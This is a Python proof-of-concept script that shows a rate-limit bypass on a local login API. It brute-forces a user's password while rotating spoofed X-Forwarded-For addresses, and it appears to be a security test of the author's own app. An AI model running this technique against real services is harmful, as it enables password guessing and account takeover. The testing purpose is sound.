import requests
import time

# Demonstrates bypass of rate-limiting.
# On Fable:
#   start with `TRUST_PROXY=1 npm start`
# On Sonnet:
#   start with `npm start`
# On Opus:
#   !!! not yet tested

debug = False

url = "http://localhost:3000/api/auth/login"
body = {
    "username": "ryan",
}
headers = {
    "Host": "localhost:3000",
    "User-Agent": "Mozilla/5.0 (Macintosh; Intel Mac OS X 10.15; rv:161.0) Gecko/20100101 Firefox/161.0",
    "Accept": "*/*",
    "Accept-Language": "en-US,en;q=0.9",
    "Accept-Encoding": "gzip, deflate, br, zstd",
    "Content-Type": "application/json",
    "Content-Length": "48",
    "Origin": "http://localhost:3000",
    "Sec-GPC": "1",
    "Connection": "keep-alive",
    "Sec-Fetch-Dest": "empty",
    "Sec-Fetch-Mode": "cors",
    "Sec-Fetch-Site": "same-origin",
    "Priority": "u=0",
    "X-FM-CSRF": "testval"
}

basePassword = "ryan"

startTime = time.perf_counter()
codesFound = {
    429: 0
}

for i in range(0, 35):
    # Guess ryan0, ryan1, ryan2, etc.
    body["password"] = basePassword + str(i)

    # Spoof original IP address
    headers["X-Forwarded-For"] = "198.51.100." + str(i) # + ", 203.0.113.5"

    response = requests.post(url, json=body, headers=headers, timeout=10)
    if response.status_code in codesFound:
        codesFound[response.status_code] += 1
    else:
        codesFound[response.status_code] = 1

    if debug:
        print(f"status code: {response.status_code}\t(#{i+1})")

    if response.status_code == 429:
        print("--------------- Encountered a 429! ---------------")

endTime = time.perf_counter()
totalTime = endTime - startTime

print(f"Completed in {totalTime:.2f} seconds.")
for code,numFound in codesFound.items():
    print(f"Received {numFound} {code}s.")

